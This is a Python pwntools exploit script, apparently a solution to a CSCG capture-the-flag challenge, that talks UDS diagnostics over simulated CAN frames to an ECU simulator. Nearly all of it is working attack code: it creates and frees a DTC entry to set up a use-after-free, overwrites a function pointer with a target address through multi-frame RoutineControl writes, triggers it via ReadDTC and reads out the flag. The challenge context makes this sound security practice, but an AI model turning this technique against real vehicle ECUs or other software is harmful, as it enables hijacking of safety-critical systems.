#!/usr/bin/env python3
from pwn import *
import struct

context.log_level = 'info'

# Trích xuất địa chỉ reset_code tự động từ file binary chạy trên Ubuntu 22.04
try:
    elf = ELF('./ecu_sim')
    reset_code_addr = elf.sym['reset_code']
    log.success(f"Found reset_code at {hex(reset_code_addr)}")
except Exception:
    log.error("Không tìm thấy file ./ecu_sim ở thư mục hiện tại. Hãy dùng docker cp để lấy file ra ngoài trước.")

# Cấu hình địa chỉ server challenge tại đây
HOST = 's74tgjyhqhbjgakwkelfv3jkg7-18088-canopysaurus.challenge.cscg.live' 
PORT = 443
io = remote(HOST, PORT, ssl=True)

def recv_frame():
    """Nhận đúng 16 byte của struct can_frame"""
    frame_data = b''
    while len(frame_data) < 16:
        chunk = io.recv(16 - len(frame_data))
        if not chunk:
            raise EOFError
        frame_data += chunk
    
    can_id, dlc, pad, res0, res1, data = struct.unpack('<IBBBB8s', frame_data)
    return can_id, dlc, data

def send_uds(payload):
    """Đóng gói UDS Payload thành CAN frame (Single Frame)"""
    assert len(payload) <= 7, "UDS payload <= 7 bytes"
    # ISO-TP Single Frame: Byte đầu là chiều dài
    data = bytes([len(payload)]) + payload
    data = data.ljust(8, b'\x00')
    
    # can_id = 0x7DF (Broadcast Request), can_dlc = 8
    frame = struct.pack('<IBBBB8s', 0x7DF, 8, 0, 0, 0, data)
    io.send(frame)

# BƯỚC 1: Chuyển sang Extended Diagnostic Session
log.info("Switching to Extended Session...")
send_uds(b'\x10\x03')
recv_frame()

# BƯỚC 2: Request Download để tạo một DTC entry
log.info("Creating a new DTC entry...")
# Payload: SID(0x34) + padding(0x00) + severity(0x01) + dtc_code(0x112233) + status(0xFF)
send_uds(b'\x34\x00\x01\x11\x22\x33\xFF')
recv_frame()

# BƯỚC 3: Clear DTC để Free object (Trigger Use-After-Free)
log.info("Freeing the DTC entry (UAF setup)...")
# Payload: SID(0x14) + dtc_code(0x112233)
send_uds(b'\x14\x11\x22\x33')
recv_frame()

# BƯỚC 4: RoutineControl (0xFF01) thực hiện Multi-frame Write để chèn con trỏ
log.info("Starting multi-frame write to overwrite function pointer...")
# Payload: SID(0x31) + sub(0x01) + routine(0xFF01) + did(0x1234) + len(12 bytes)
send_uds(b'\x31\x01\xFF\x01\x12\x34\x0C')
recv_frame()

# Khởi tạo data chèn vào data[] của did_record_t (bắt đầu từ offset 4)
# Byte 0 -> dtc.status = 0xFF (Để thỏa mãn điều kiện bitmask khi ReadDTC)
# Byte 1..3 -> severity & count = 0x00
# Byte 4..11 -> dtc.report_fn = địa chỉ của reset_code
payload_data = b'\xFF\x00\x00\x00' + p64(reset_code_addr)

# Chia thành các block 3-byte (Vì tối đa 1 frame UDS payload là 7 byte, SID tốn 4 byte)
chunks =[payload_data[i:i+3] for i in range(0, len(payload_data), 3)]

for chunk in chunks:
    # 0x31 0x03 0xFF 0x01 + data
    send_uds(b'\x31\x03\xFF\x01' + chunk)
    recv_frame()

# BƯỚC 5: Trigger gọi hàm đã bị overwrite thông qua ReadDTC
log.info("Triggering the overwritten function pointer via ReadDTC...")
# Payload: SID(0x19) + sub(0x02) + mask(0xFF)
send_uds(b'\x19\x02\xFF')

# Đọc frame trả lời của chính service 0x19 trước
recv_frame()

# BƯỚC 6: Lấy và xuất cấu trúc Flag CAN frames
log.success("Retrieving flag...")
flag = ""
try:
    while True:
        can_id, dlc, data = recv_frame()
        # 0x7E8 là ID phản hồi. Byte đầu là 0xFF được set tại reset_code
        if can_id == 0x7E8 and data[0] == 0xFF:
            chunk_len = dlc - 1
            flag += data[1:1+chunk_len].decode('utf-8')
            if '}' in flag:
                break
except Exception as e:
    pass

log.success(f"Flag captured: {flag}")